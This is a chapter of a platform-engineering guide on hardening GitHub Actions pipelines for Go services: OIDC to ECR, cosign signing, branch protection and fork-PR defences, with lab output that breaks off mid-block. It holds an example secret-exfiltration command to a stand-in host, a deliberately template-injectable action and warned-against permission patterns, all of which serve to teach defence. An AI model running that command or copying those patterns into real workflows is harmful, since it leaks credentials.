# 15.02: Application CI/CD pipelines

> The application-side CI/CD pipeline for the Bookstore Platform: GitHub
> Actions for the Go services (catalog, orders, payments-worker). Stages
> in real order with real action names; build caching strategy (Go
> modules + Docker buildx GHA cache); fail-fast; branch protection rules
> and required-vs-optional checks; the **"CI ate my repo" footgun**
> (untrusted-PR-with-secrets) and how the workflows defeat it; GitHub
> Actions **OIDC trust for ECR push** (no static AWS keys, ever);
> branch-environment separation. Walks the reader stage-by-stage through
> [`examples/bookstore-platform/ci/.github-workflows-catalog.yml`](../examples/bookstore-platform/ci/.github-workflows-catalog.yml).
> Deepens Part 07 ch.03 (which was generic, single-runtime, ghcr.io) by
> adding multi-arch, ECR + OIDC, integration test suites, the GitOps PR
> seam (two-repo), and the security-side rules that make a multi-service,
> multi-environment, multi-team CI safe at the platform level.

**Estimated time:** ~45 min read · ~90 min hands-on (the lab job ran about
2 minutes)

**Prerequisites:** [Part 07 ch.03](../07-delivery/03-cicd-pipeline.md):
generic CI you'll now deepen for multi-service ECR · [Part 15
ch.01](./01-pr-to-production-lifecycle.md): loop stages that frame the
pipeline · [Part 14
ch.07](../14-eks-in-production-a-to-z/07-infrastructure-cicd-and-drift.md):
sibling infra CI/CD via OIDC

**Lab tier:** A, with no cluster (`cluster=none`). The recording covers
sections 4 to 6 of this chapter; sections 0 to 3 were not recorded. The script
is [`labs/15-02-actions.sh`](../examples/security-lab/labs/15-02-actions.sh)
and the recording is
[`evidence/15-02.txt`](../examples/security-lab/evidence/15-02.txt). It ran on
a GitHub Actions runner (4 vCPU) in about 2 minutes: [run
51017250661](https://github.com/abd-ulbasit/bookstore-kubernetes-guide/actions/runs/51017250661).
"Lab step N" in this chapter means step N of the script, not a
section of the chapter. The tools are act 0.2.99 in host mode (`-P
ubuntu-latest=-self-hosted`, so no container), zizmor 1.31.1 and git-cliff
2.14.2. The script checks each download against the checksum its release
publishes, and the recording has 0 failed checks. The script needs `curl`,
`git`, `tar`, `awk`, `bash` and `node`, because act in host mode runs Node
actions on the machine itself.

No cluster and no container were created. The evidence file's header says
"a kind cluster of 0 nodes": that is the harness's wording for
`cluster=none`, not a cluster. Everything the lab writes is under its
temporary directory, which it removes at the end. That includes Go's own
caches: the script sets `GOPATH`, `GOCACHE` and `GOMODCACHE` there, because
`XDG_CACHE_HOME` does not move them. On macOS Go keeps its build cache in
`~/Library/Caches/go-build`, and the module cache is `~/go/pkg/mod` on every
system. The footprint, from lab step 8: 61 MB of tools, 286 MB in act's
cache directory (the Go toolchain `actions/setup-go` downloads, and its
clone of that action), 251 MB of downloaded Go modules, 478 MB of Go build
cache and 26 MB for the rest of the work directory, 1.1 GB in all (GNU `du`
on Linux counts each directory once, so the last figure leaves out the other
four; macOS `du` prints the full 1.1 GB on the last line). At the end of the
run 1.4 GiB of the runner's 15.3 GiB was in use, and the pressure stall
totals since boot were 3 and 3 microseconds, so memory did not stall. Peak
use was not sampled.

Not run: the runner-side workflow of section 5, the `--debug` re-run,
release-please, `gh release` and the `$/` form of a local action. Each is
under [Cited, not run](#cited-not-run).

**You'll know after this:**

- author a GitHub Actions workflow with build → test → scan → multi-arch image
  push to ECR in real stage order
- configure GitHub Actions OIDC trust for ECR push (no static AWS keys, ever)
- design build caching for Go modules + Docker buildx GHA cache to keep CI short
- defeat the "CI ate my repo" footgun (untrusted-PR-with-secrets) with
  `pull_request_target` discipline
- configure branch protection + required checks that map to environment
  promotion gates
- run a composite action in act, tie a release tag to the digests it pins, and
  say what act cannot show

<!-- tags: app-cicd, ci-cd, supply-chain, gitops, eks -->

## Why this exists

[ch.15.01](01-pr-to-production-lifecycle.md) drew the eight-stage loop;
stages 1–4 (commit, PR, CI, review/merge) and the front half of stage 5
(GitOps PR opened) are the **application CI pipeline**. Part 07 ch.03
already shipped a generic GitHub Actions workflow for the v1 Bookstore:
GHCR push, matrix over four services, the cosign keyless flow. That
chapter's job was teaching the *shape* of the pipeline.

This chapter's job is the production deepening. Three concrete gaps
between the v1 workflow and a real platform CI:

1. **Cloud-specific push paths**: the platform pushes to **ECR**, not
   GHCR, via short-lived OIDC role assumption (no static `AWS_ACCESS_KEY`
   in repository secrets). Part 14 ch.07 set up the same OIDC trust for
   Terraform's `apply`; application CI now consumes it.

2. **Per-service integration test suites**: the v1 services ship no
   tests; the v2 services have real test profiles (catalog reads a DB,
   orders writes a DB and publishes events, payments-worker consumes
   events and calls a payment-provider stub). Each workflow brings up
   the dependencies as GitHub Actions service containers and enforces a
   coverage gate calibrated to the service's risk profile.

3. **The GitOps-PR seam, in detail**: Part 07 ch.03 ended with `kustomize
   edit set image` + `git commit` on the same repo. The platform CI/CD
   pipeline opens a **PR against a separate GitOps repo** (the trust
   direction from ch.15.01); that PR's `body:` carries the cosign
   identity for human reviewers; the dev overlay PR auto-merges, the
   staging/prod overlay PRs require human review.

The chapter also names the **two pipeline-shaped security failures** Part
15 cares about most:

- **The "CI ate my repo" footgun**: an untrusted PR (from a fork or an
  external contributor) running a workflow that has access to secrets. A
  single `echo "$AWS_SECRET" > /tmp/x; curl evil.com -d @/tmp/x` step
  exfiltrates every secret the workflow can see. The workflows in
  [`examples/bookstore-platform/ci/`](../examples/bookstore-platform/ci/)
  prevent it with an environment, a narrow token and no
  `pull_request_target`; this chapter shows how (path filters, the
  `if: github.event_name == 'push'` convenience, the
  `pull_request_target` *non*-pattern).

- **Mutable action versions**: a workflow that uses `@v3` runs whatever that
  tag points at on its next run. This chapter pins every third-party action to
  a commit SHA, with the release in a comment, and explains why under How it
  works.

This is the *Building Platform Services* concern from *Production
Kubernetes* ch.11 made specific to GitHub Actions + ECR + cosign; the
*Continuous Delivery* discipline from ch.15.01 turned into a real,
runnable workflow file.

## Mental model

**Application CI is a DAG of evidence-producing gates; its last step is
opening a PR. The platform's invariants are: trust direction, secret
scope, branch-environment mapping, and fail-fast.**

- **Trust direction (the one rule from ch.15.01).** CI **never** holds a
  cluster credential. CI gets:
  - ECR push permissions (via OIDC role assumption, short-lived; no
    static keys)
  - GitOps repo PR-write permissions (via a fine-grained PAT or GitHub
    App token, scoped to `contents: write` + `pull-requests: write` on
    *only* that repo)
  CI does **not** get: a `kubeconfig`, Argo CD admin tokens, Vault
  tokens, cluster service-account JWTs. Compromising CI compromises the
  registry + the GitOps repo's PR queue (bad enough, see "CI ate my
  repo" below), but **does not** give an attacker arbitrary cluster
  control. The cluster's apply rights belong to Argo CD's controller
  alone.

- **The DAG of evidence (stages 1–5 from ch.15.01).** Each stage's
  output is the next stage's input, and each output is queryable
  evidence:

  ```
  lint-test  ──►  integration-test  ──►  scan  ──►  build-sign-push  ──►  update-gitops-pr
   ↓             ↓                      ↓          ↓                     ↓
   coverage     test artefact           Trivy      digest + cosign       PR + body
   profile      (DB+broker logs)        report     cert + Rekor log      with cert
  ```

  The DAG's gates fire in order: lint failures stop before integration
  spends 5 minutes; integration failures stop before scan; HIGH/CRITICAL
  CVEs stop before signing. **Fail-fast** is not a slogan; it is the
  contract that lets the pipeline scale (a dozen services × multiple
  PRs/day) without blocking on shared infrastructure.

- **Per-service workflows, not one mega-workflow.** Each service in
  [`examples/bookstore-platform/ci/`](../examples/bookstore-platform/ci/)
  is one workflow file with **path filters** (`paths:
  ['app/catalog/**']`). A PR that touches only `app/orders/` does **not**
  run the catalog workflow. This is the platform-scale alternative to
  the v1 matrix-of-services pattern: per-service workflows isolate
  failure (one service's red workflow doesn't block another's merge),
  scale linearly (add a service = add a workflow file, no central
  re-wiring), and let each service tune its own test profile (catalog's
  70%-coverage vs payments-worker's 80%).

- **Coverage gates are calibrated to *risk*, not vibe.** catalog (read-
  only): no coverage gate, race detector on. orders (writes orders): 70%
  on `main` only: PRs are informational. payments-worker (money): 80%
  on every event, including PRs. The asymmetry encodes a real product
  decision: a money-handler bug is unrecoverable; a catalog read bug is
  a refresh. Cargo-culting one threshold across services trains
  developers to ignore it.

- **Branch-environment mapping is a *config*, not a workflow change.**
  `main` → `dev` overlay (auto-merge). Staging and prod do not get a build
  of their own: a promotion PR moves the digest that `main` built into the
  next overlay ([15.04](04-multi-environment-promotion.md)). Part 15 ch.04 shows the ApplicationSet that makes the
  env-overlay mapping declarative; this
  chapter wires the `main` → `dev` path so the rest is a configuration
  change.

- **The "CI ate my repo" footgun is blocked by an environment, not by an
  `if:`.** Four layers of defence, strongest first:
  1. The `bookstore-publish` environment on the build-sign-push and
     update-gitops-pr jobs. It holds the AWS role ARN and the GitOps token,
     requires a reviewer, and allows deployments from `main` only. A job that
     names an environment gets that environment's secrets and an OIDC `sub`
     claim that contains the environment name. A workflow on another branch
     fails before its first step, even if its copy of the workflow file was
     edited.
  2. Fork PRs get no secrets and a read-only `GITHUB_TOKEN`, from GitHub
     itself ([security hardening guide](https://docs.github.com/en/actions/security-guides/security-hardening-for-github-actions)).
  3. The `if: github.event_name == 'push' && github.ref == 'refs/heads/main'`
     guard on those jobs. It is a convenience. On a `pull_request` run the
     workflow file is the merge commit's copy, so a PR can edit the `if:`
     itself. It keeps fork PRs out in practice; the environment is what
     stops same-repository branches.
  4. `permissions:` is `contents: read` at workflow level, and no job widens
     it for anything it does not need. No `pull_request_target` trigger
     appears anywhere: it runs in the base branch's context with secrets, and
     the chapter's workflows do not use it for build, test or push.

The trap to keep in view: a CI that *gets it 90% right* is a CI that
ships an unsigned image or one wrong AWS-key environment, and the
fragility is invisible until the moment it matters. The discipline
(stated plainly): **CI's job is to produce evidence and a commit, and
*not* to hold cluster credentials, and *not* to run untrusted code with
secrets**. If those three rules hold, the rest is performance tuning.

## Threats and controls

Four threats are specific to application CI. The rest of the Part covers the
operations around them.

| Threat | Control taught here | Goes deeper |
|---|---|---|
| A fork PR runs untrusted code next to your secrets | Fork PRs get no secrets and a read-only token ([GitHub's hardening guide](https://docs.github.com/en/actions/security-guides/security-hardening-for-github-actions)). Signing, push and the GitOps PR run only on a push to `main`. No `pull_request_target` | [07.03](../07-delivery/03-cicd-pipeline.md) |
| A long-lived cloud key sits in the repo | OIDC: the job trades a short-lived token for role credentials | [14.07](../14-eks-in-production-a-to-z/07-infrastructure-cicd-and-drift.md) |
| A token can write more than its job needs | `contents: read` at workflow level. Each job asks for more in its own `permissions:`. The GitOps PAT covers one repo | [07.03](../07-delivery/03-cicd-pipeline.md) |
| A tag on a third-party action moves to malicious code | Every third-party action pinned to a commit SHA, with the release in a comment | [05.03](../05-security/03-supply-chain.md), [07.03](../07-delivery/03-cicd-pipeline.md) |

## Diagrams

### The Bookstore catalog workflow: five jobs, real action names (Mermaid)

The
[`examples/bookstore-platform/ci/.github-workflows-catalog.yml`](../examples/bookstore-platform/ci/.github-workflows-catalog.yml)
DAG. Solid arrows are `needs:`; dashed arrows are the *outputs* each job
produces and the next consumes. The dotted boundary is the **CI/CD seam**
(ch.15.01): the last node is a PR, not a deploy.

```mermaid
flowchart TD
    push["git push / merged PR<br/>(paths: app/catalog/**)"]
    lt["lint-test<br/>actions/setup-go<br/>golangci-lint-action (golangci-lint v2.15.0)<br/>go test -short -race -coverpkg=./..."]
    it["integration-test<br/>Postgres contract test<br/>(testcontainers, no service container)<br/>go test -race -run TestPostgresRepo_Contract"]
    sc{"scan<br/>trivy-action (Trivy v0.76.1)<br/>exit-code 1, HIGH+CRITICAL"}
    bsp["build-sign-push  [environment: bookstore-publish]<br/>docker/build-push-action (amd64+arm64)<br/>configure-aws-credentials (OIDC)<br/>amazon-ecr-login<br/>cosign-installer (cosign v3.1.4)<br/>cosign sign --recursive + CycloneDX attest<br/>attest-build-provenance (SLSA)<br/>download-syft (syft v1.55.0)"]
    gp["update-gitops-pr  [environment: bookstore-publish]<br/>checkout (GITOPS_REPO, no persisted token)<br/>kustomize v5.8.1 edit set image, images/ Component only<br/>size guard: one file, at most 8 changed lines<br/>create-pull-request (GITOPS_PR_TOKEN)"]
    fail["FAIL the pipeline<br/>(stops BEFORE sign/push)"]
    git[("GitOps repo PR<br/>kustomize/overlays/dev<br/>(new digest)")]
    argo["Argo CD<br/>(Part 07 ch.04 — pulls)"]

    push --> lt --> it --> sc
    sc -- "clean" --> bsp -- "if push to main" --> gp
    sc -- "HIGH/CRITICAL" --> fail
    gp --> git
    git -. "CI/CD seam (ch.15.01)" .-> argo
```

### Branch-environment mapping (ASCII)

```
 EVENT                    BRANCH/REF                        OVERLAY    REVIEW
 ───────────────────────────────────────────────────────────────────────────────
 pull_request -> main     any feature/* branch              (none -    PR review
                                                            no push)   (1+ approver)
 push (merged PR)         refs/heads/main                   dev        auto-merge
 promotion PR (GitOps)    no rebuild: the same digest      staging    1 reviewer
                          moves to the next overlay        prod       2 reviewers
                          *Part 15 ch.04                                + on-call
 ───────────────────────────────────────────────────────────────────────────────
 The workflow's `if:` (a convenience) and its environment (the boundary):
   build-sign-push:     if: github.event_name == 'push' && github.ref == 'refs/heads/main'
                        environment: bookstore-publish   (main only, one reviewer)

 Fork PRs and same-repository branches, and what each can reach:
   - fork PR -> ONLY lint-test + integration-test + scan run
   - fork PR -> NO secrets (GitHub omits them) and a read-only token
   - same-repository branch -> it can edit the workflow file, but the
     environment's branch rule refuses the publish job unless the run is on main
   - merged PR (on main) -> the FULL pipeline runs (push + sign + PR)
```

## Hands-on with the Bookstore Platform

**Assumed working directory: the guide repo root (`full-guide/`).** This
chapter's hands-on is reading
[`examples/bookstore-platform/ci/.github-workflows-catalog.yml`](../examples/bookstore-platform/ci/.github-workflows-catalog.yml)
job-by-job, then running the *locally-reproducible* pieces of the
pipeline (the same idea as Part 07 ch.03: what doesn't need OIDC or ECR
is shown runnable). The chapter is deliberately one workflow walk-through;
the orders and payments-worker workflows differ only in the test
profile, and their differences are summarised at the end.

### 0. What you can run locally (no OIDC, no ECR)

Mirror of Part 07 ch.03's local approximation, run from the repo root.
This is the **front half of the DAG** (stages 1–3); the back half needs
real cloud credentials.

```sh
# Stage 1 mirror — lint-test, locally:
cd examples/bookstore-platform/app/catalog        # the catalog service source
go mod download
go vet ./...
golangci-lint run --timeout=5m ./...
go test -short -race -count=1 -coverpkg=./... -coverprofile=coverage.out ./...
go tool cover -func=coverage.out | tail -1        # the same number CI prints

# Stage 2 mirror: the Postgres contract test. testcontainers starts its own
# Postgres, so Docker must be running on your machine:
go test -race -count=1 -timeout=5m -run TestPostgresRepo_Contract ./...

# Stage 3 mirror — Trivy scan, locally:
trivy fs --severity HIGH,CRITICAL --exit-code 1 --ignore-unfixed examples/bookstore-platform/app/catalog
# CI runs the same flags on Trivy v0.76.1. A clean local scan means a clean
# CI scan, modulo CVE-database drift since Trivy publishes daily.
```

This is stages 1–3 verbatim. Stage 4 (build-sign-push) and stage 5
(update-gitops-pr) need ECR, OIDC and the GitOps repo token, so they run only
in CI. The [`sbom-and-sign.sh`](../examples/bookstore-platform/ci/sbom-and-sign.sh)
helper in the examples signs with the operator's own login, which is a
different identity from the workflow's ([15.03](03-image-signing-and-provenance.md)).
This chapter does not run it. Read it to see the steps, and verify with the
Quick Reference instead.

### 1. The workflow, job by job

Open
[`examples/bookstore-platform/ci/.github-workflows-catalog.yml`](../examples/bookstore-platform/ci/.github-workflows-catalog.yml).
Five jobs, wired by `needs:`. Each is a "stage" from ch.15.01.

**Job 1: `lint-test`** (`runs-on: ubuntu-latest`). Path-filtered to
`app/catalog/**`. Sets up Go from the module's own `go` line
(`go-version-file`), so the toolchain cannot drift from `go.mod`, with the
module cache keyed by `go.sum`. Runs `go vet`, `golangci-lint` v2.15.0 (via
the official action), then `go test -short -race -count=1 -coverpkg=./...
-coverprofile=coverage.out`. `-short` skips the Postgres contract test, which
job 2 runs. The
`-coverpkg=./...` is important: by default Go counts coverage only in the
test's *own* package, which under-reports for a service with cross-
package tests. Uploads `coverage.out` as an artifact. **No cloud
credentials, no registry access.** This job runs on **every** PR and
**every** push: the fail-fast gate. Permissions are `contents: read`. The
catalog source it builds is in this guide's examples tree.

**Job 2: `integration-test`** (`needs: lint-test`). Runs
`TestPostgresRepo_Contract`. The test starts Postgres 16 with testcontainers,
the repository applies the catalog's migration when it starts, and the
contract runs against that database. The job needs Docker on the runner,
which GitHub-hosted Ubuntu runners provide, and no service container.
Orders and payments-worker declare Postgres and RabbitMQ **service
containers** instead. GitHub runs each one as a real container on the
runner, and the `health-cmd` makes the runner wait for readiness before the
first step. Both images are pinned by digest. Those two services have no
integration tests in this guide yet, so their job passes with nothing to run
until one exists. **No cloud credentials.**

**Job 3: `scan`** (`runs-on: ubuntu-latest`, `needs: integration-test`).
Trivy filesystem scan over the service's directory, with Trivy pinned to
v0.76.1 (`version`, the pin the guide's own scan workflow uses), `severity:
HIGH,CRITICAL`, `exit-code: '1'`, and `ignore-unfixed: true`.
`ignore-unfixed: true` is the deliberate choice (Part 07 ch.03 explains
the trade-off): CVEs with no upstream fix can't be remediated by a
rebuild, so gating on them is a false gate; the mitigation is *continuous
re-scanning* of published images (Part 05 ch.03). The job uploads the
report as an artifact for human inspection on failures. **No cloud
credentials yet.**

**Job 4: `build-sign-push`** (`runs-on: ubuntu-latest`, `needs: scan`,
`if: github.event_name == 'push' && github.ref == 'refs/heads/main'`).
**This is the first job that needs cloud credentials. It runs in the
`bookstore-publish` environment, which is the boundary; the `if:` is a
convenience** (the footgun section below explains why). A fork PR never
reaches this job. On a merged-to-`main` push:

1. `aws-actions/configure-aws-credentials` with `role-to-assume:
   ${{ secrets.AWS_ROLE_ARN_ECR }}` and `audience: sts.amazonaws.com`: 
   GitHub mints a short-lived JWT (the `id-token: write` permission
   on this job), STS exchanges it for role credentials that expire with the
   role session (one hour by default, see How it works). **No long-lived AWS
   key is ever stored in the repo.**
2. `aws-actions/amazon-ecr-login`, pinned by SHA (v2.1.7), logs Docker into
   ECR with those credentials.
3. `docker/setup-qemu-action` + `docker/setup-buildx-action` set
   up multi-arch builds. QEMU emulates arm64 on the amd64 runner: slow
   but reliable; for high-throughput builds, use a self-hosted arm64
   runner (Graviton) and skip QEMU. Part 14 ch.09 covers the Graviton
   migration; the workflow is **already Graviton-
   ready** because it builds multi-arch.
4. `sigstore/cosign-installer` installs the cosign CLI at the version named by
   `cosign-release` (v3.1.4, as in
   [07.03](../07-delivery/03-cicd-pipeline.md)).
   `anchore/sbom-action/download-syft` installs syft at `syft-version`
   (v1.55.0).
5. `docker/build-push-action` builds the multi-stage Dockerfile,
   pushes the multi-arch manifest to ECR, tagged `sha-<COMMIT>` AND
   `latest-main`. The action exposes the manifest digest as
   `steps.build.outputs.digest`. `provenance: false` and
   `sbom: false` turn off BuildKit's own attestations. They are unsigned, so
   the chapter keeps one signed form for each: the CycloneDX SBOM in steps 7
   and 9, and the SLSA provenance in step 10.
6. **Trivy again**: this time against the *pushed digest*
   (`image-ref: ...@${{ steps.build.outputs.digest }}`). This catches
   CVEs in the base image (distroless still has packages, `glibc`,
   `tzdata`, that may have published CVEs after the image was last
   refreshed). Same `--exit-code 1` gate. The two scans complement: the
   filesystem scan catches Go-module CVEs, the image scan catches
   base-layer CVEs.
7. `syft <IMAGE>@<DIGEST> -o cyclonedx-json` writes a CycloneDX SBOM for the
   digest.
8. `cosign sign --yes --recursive <IMAGE>@<DIGEST>`: **keyless**.
   `--recursive` signs each platform image in the index, not only the index
   (cosign's own help text). [15.03](03-image-signing-and-provenance.md)
   unpacks this. In short: the runner uses its `id-token` JWT to authenticate
   to Sigstore Fulcio, which issues a ~10-minute X.509 cert
   bound to *this workflow's identity* (the cert's SAN is
   `https://github.com/GITHUB_ORG/REPO/.github/workflows/catalog.yml@refs/heads/main`:
   a Kyverno `verifyImages` rule can match exactly that). The cert +
   signature + a Rekor entry are stored; **no long-lived signing key is
   stored**.
9. `cosign attest --type cyclonedx --predicate <SBOM> <IMAGE>@<DIGEST>`:
   the SBOM is bound to the digest as a cosign attestation, so a
   consumer can `cosign verify-attestation` and trust the SBOM via the
   signature chain.
10. `actions/attest-build-provenance`, pinned by SHA (the pin 07.03 uses, v4.2.2),
    writes a SLSA provenance statement for the digest to GitHub's attestation
    store, signed with the workflow identity. [15.03](03-image-signing-and-provenance.md)
    verifies it with `gh attestation verify`. The job needs `attestations:
    write` and `id-token: write`.
11. The digest is written to `digest.txt` and uploaded as an artifact
    `digest-catalog`. Per-leg fan-in (Part 07 ch.03's matrix-fan-in
    note): a matrix-job's `outputs:` collapses to the last-finishing
    leg, so artifact-per-leg is the correct pattern.

**Job 5: `update-gitops-pr`** (`runs-on: ubuntu-latest`,
`needs: build-sign-push`, the same `if:` and the same `bookstore-publish`
environment, because the GitOps token lives there). The CI/CD seam.

1. `actions/checkout` with `repository: ${{ vars.GITOPS_REPO }}`:
   checks out the **GitOps repo**, not the app repo. `token:
   ${{ secrets.GITOPS_PR_TOKEN }}` (a fine-grained PAT or GitHub App
   token scoped to `contents: write` + `pull-requests: write` on the
   GitOps repo *only*). `persist-credentials: false` keeps that token out of
   the checkout's `.git/config`.
2. `actions/download-artifact` for `digest-catalog`.
3. Install **pinned** kustomize (`v5.8.1`, the version kubectl v1.37.2 embeds)
   from its release tarball, and check the tarball's SHA-256 against the
   release's `checksums.txt` before extracting. Never the
   `install_kustomize.sh` master script (Part 07 ch.03's anti-pattern
   warning).
4. Validate the digest format (`grep '^sha256:'`): refuse to write an
   empty or malformed digest. The shell guard catches the failure mode
   where a previous job silently produced an empty artifact, which would
   otherwise commit a broken image ref into the GitOps repo (a
   `bookstore/catalog@` with no digest = unsearchable, unfetchable, and
   `kubectl apply` would only fail at admission, after Argo CD synced
   it).
5. Edit only the dev pins, in `gitops/kustomize/overlays/dev/images/`, a
   Kustomize Component that holds nothing but the `images:` list.
   `kustomize edit` rewrites the whole file it touches, so the job checks the
   result: only that one file may change, at most eight lines may change, and
   `kustomize build` of the dev overlay must render the new reference. A larger
   diff fails the job. This is the layout 15.04 uses for prod, and the layout
   the release workflow in this repository uses.
6. `peter-evans/create-pull-request` (v7.0.11) opens a PR on a branch
   `bump/catalog-<SHA>`. The PR body includes the source workflow run
   ID and the commit SHA, so a reviewer can trace back to the cosign
   identity. The PR is opened with a PAT or App token, not `GITHUB_TOKEN`: a
   PR that `GITHUB_TOKEN` opens starts no checks, so the required checks never
   run ([07.03](../07-delivery/03-cicd-pipeline.md) shows it, and GitHub's
   [token documentation](https://docs.github.com/en/actions/security-for-github-actions/security-guides/automatic-token-authentication)
   gives the rule). **No auto-merge
   enabled here**. That is a branch-protection
   *rule* in the GitOps repo, not a workflow choice. The dev overlay PR
   may auto-merge if branch protection allows; staging/prod overlay PRs
   require human review ([15.04](04-multi-environment-promotion.md)).

The five jobs are the eight stages from ch.15.01's loop, stages 3–5,
mapped 1:1 onto a runnable workflow file.

### 2. The orders and payments-worker workflows: what differs

The
[`.github-workflows-orders.yml`](../examples/bookstore-platform/ci/.github-workflows-orders.yml)
and
[`.github-workflows-payments-worker.yml`](../examples/bookstore-platform/ci/.github-workflows-payments-worker.yml)
files differ from catalog only in the test profile, calibrated to risk:

| Aspect | catalog | orders | payments-worker |
| --- | --- | --- | --- |
| Test profile | unit + Postgres IT | + RabbitMQ IT | + RabbitMQ IT + provider stub |
| Coverage gate | none | 70%, main only | 80%, every event |
| Race detector | unit + IT | unit + IT | unit + IT (concurrent consumer) |
| Integration timeout | 5m | 8m | 10m |

The rationale: catalog is read-only (a bug = a refresh), orders writes to
DB and publishes events (a bug = an inconsistent order, recoverable),
payments-worker handles money (a bug = a double-charge, unrecoverable).
The coverage gates are calibrated, not cargo-culted; the race detector is
on in the integration suite of payments-worker because its consumer pool
runs concurrent goroutines and a race here doubles a charge.

### 3. The "CI ate my repo" footgun, demonstrated by negation

Open the catalog workflow at the top:

```yaml
permissions:
  contents: read
```

This is the *workflow-level* permission set, read-only. A fork PR's workflow
runs
with this set, **minus** any secrets (GitHub omits secrets for fork PRs
by default). The `if: github.event_name == 'push' && github.ref ==
'refs/heads/main'` guard on `build-sign-push` and `update-gitops-pr`
means: a PR that adds a step like `run: printenv` could reach the job's
secrets *if the PR's copy of the workflow is the one that runs*, and on a
`pull_request` run it is. So the `if:` alone is not a boundary. The boundary
is the `bookstore-publish` environment: its required reviewer and main-only
deployment rule stop the job before any step runs, whatever the file says.
Narrow workflow permissions and the environment are the structural defence. The two anti-patterns
to **never** use:

```yaml
# DO NOT use pull_request_target for build/test — it runs in the BASE
# branch's context, has access to secrets, and is the single most common
# fork-PR-exfiltrates-credentials vector. Use it only for non-mutating
# operations like label-on-PR.
on:
  pull_request_target:        # <-- DANGER

# DO NOT widen workflow-level permissions to write — set them on the JOB
# that needs them, not the workflow:
permissions:
  contents: write             # <-- workflow-wide write; bad
  packages: write             # <-- workflow-wide write; bad
```

The catalog workflow does neither. ch.15.03 shows the cosign cert that
makes the safe pattern *enforceable at admission* via Kyverno
`verifyImages`.

### 4. A composite action for the steps the Go services share

**Run it with its script.** The blocks in sections 4 to 6 show what
[labs/15-02-actions.sh](../examples/security-lab/labs/15-02-actions.sh) runs,
so do not paste them as they stand.
From the root of the repository:
`bash full-guide/examples/security-lab/labs/15-02-actions.sh`.

Each Go template sets up Go the same way in two of its jobs. In the catalog
template, `actions/checkout` and `actions/setup-go` appear at lines 130 and
133, and again at 187 and 190. The orders and payments-worker templates
repeat the pair in the same way. A composite action puts the shared steps
in one file, and each job calls it with a few inputs. The two jobs do not
run the same tests, though: `lint-test` runs `go vet`, then lint, then the
unit tests with coverage, and `integration-test` runs one test with
`-run TestPostgresRepo_Contract -timeout=5m` and has no `go vet`. The action
takes the flags as an input, so the second job could call it with those
flags, and it would then also run `go vet`.

A composite action has no jobs. The caller's job runs it as one step, the
caller's log shows that one step, and it cannot read secrets. A
[reusable workflow](https://docs.github.com/en/actions/concepts/workflows-and-actions/reusable-workflows)
is the other tool: it has jobs, it can take secrets, and it logs every job
and step. The rule this chapter uses is short. Steps inside one job go in a
composite action. Whole jobs, secrets or a different runner go in a reusable
workflow. The Bookstore already has the reusable workflow:
`.github/workflows/bookstore-pipeline.yml` starts its `workflow_call` at
line 28, and `bookstore-pipeline-check.yml` calls it once per service
through a matrix. [Part 07 ch.03](../07-delivery/03-cicd-pipeline.md)
covers that call, so this section does not repeat it.

The action lives at `ci/actions/go-ci/action.yml`. The lab copies it to
`.github/actions/go-ci/` in a throwaway service repository, which is where
the action's own comment tells a service repository to put it. Lab step 2
printed its `inputs:` and `runs:` blocks. The name, the description and a
comment that lists what the action leaves out sit above that part of the
file.

```bash
sed -n '/^inputs:/,$p' .github/actions/go-ci/action.yml
```

<!-- gate: output -->
```
inputs:
  working-directory:
    description: The service directory, relative to the repository root. It holds go.mod and go.sum.
    required: true
  test-flags:
    description: Flags for go test, separated by spaces.
    required: false
    default: '-short -race -count=1'
  cache:
    description: 'Use the Go module and build cache, keyed by go.sum. "true" or "false".'
    required: false
    default: 'true'

runs:
  using: composite
  steps:
    - name: Set up Go from the module's go.mod
      uses: actions/setup-go@b7ad1dad31e06c5925ef5d2fc7ad053ef454303e # v7.0.0
      with:
        go-version-file: ${{ inputs.working-directory }}/go.mod
        cache: ${{ inputs.cache }}
        cache-dependency-path: ${{ inputs.working-directory }}/go.sum
    - name: go mod download, go vet, go test
      shell: bash
      working-directory: ${{ inputs.working-directory }}
      env:
        TEST_FLAGS: ${{ inputs.test-flags }}
      run: |
        set -euo pipefail
        go mod download
        go vet ./...
        # The flags are meant to split into words.
        # shellcheck disable=SC2086
        go test $TEST_FLAGS ./...
```

The inputs are `working-directory` (the service directory, with `go.mod`
and `go.sum`), `test-flags` (default `-short -race -count=1`) and `cache`
(the setup-go cache, keyed by `go.sum`). The shell step passes the flags
through `env:`, as `TEST_FLAGS`, and never writes `${{ inputs.test-flags }}`
into `run:`. The next lab step shows why that matters.

The lab's caller is a workflow with one job. Lab step 2 printed it, and the
block below cuts it to the step that calls the action:

```bash
cat .github/workflows/ci.yml
```

<!-- gate: output -->
```
# ...
      - name: The steps every Go service shares, as one step
        uses: ./.github/actions/go-ci # zizmor: ignore[self-repository]
        with:
          working-directory: app/catalog
          cache: 'false' # act has no cache service here
```

The `# zizmor: ignore[self-repository]` comment keeps the `./` form. GitHub
recommends `$/`, which needs no checkout ([find and customize
actions](https://docs.github.com/en/actions/how-tos/write-workflows/choose-what-workflows-do/find-and-customize-actions)).
That page says the syntax is not available on GitHub Enterprise Server. The
[GitHub changelog post for
it](https://github.blog/changelog/2026-07-01-reference-same-repository-actions-with-self-repository-syntax/)
says it needs runner 2.336.0 or newer. This repository keeps `./` because
actionlint 1.7.12 rejects `$/`; the comment that says so is in
`.github/workflows/bookstore-pipeline-check.yml`, lines 53 to 55. A `./`
action is read from the checked-out workspace, so the caller checks out first.
The action's own comment lists what it leaves out: the checkout,
`harden-runner` (which must be the first step of the job, so it stays in the
caller), secrets, and `golangci-lint` with everything from the scan stage on.
It runs with whatever permissions the caller's job has.

Lab step 2 then runs zizmor, the workflow linter, on the caller and the
action:

```bash
zizmor --offline --no-progress --color never --format plain .github/workflows/ci.yml .github/actions/go-ci/action.yml 2>&1 | grep -v '^ INFO'
echo "zizmor exit code: ${PIPESTATUS[0]}"
```

<!-- gate: output -->
```
No findings to report. Good job! (1 ignored, 2 suppressed)
zizmor exit code: 0
```

The ignored finding is the `self-repository` one above. The 2 suppressed are
pedantic audits that zizmor hides by default, `anonymous-definition` and
`concurrency-limits`, both on `ci.yml`; `--pedantic` shows them. The second is
the one that asks a workflow for a `concurrency` key, which section 5
explains. Lab step 3 is deliberate. It writes the same kind of action with the
input in `run:`:

```bash
zizmor --offline --no-progress --color never --format plain .github/actions/go-bad/action.yml 2>&1 | grep -v '^ INFO'
echo "zizmor exit code: ${PIPESTATUS[0]}"
```

<!-- gate: output -->
```
error[template-injection]: code injection via template expansion
  --> .github/actions/go-bad/action.yml:11:24
   |
11 |       run: go test ${{ inputs.test-flags }} ./...
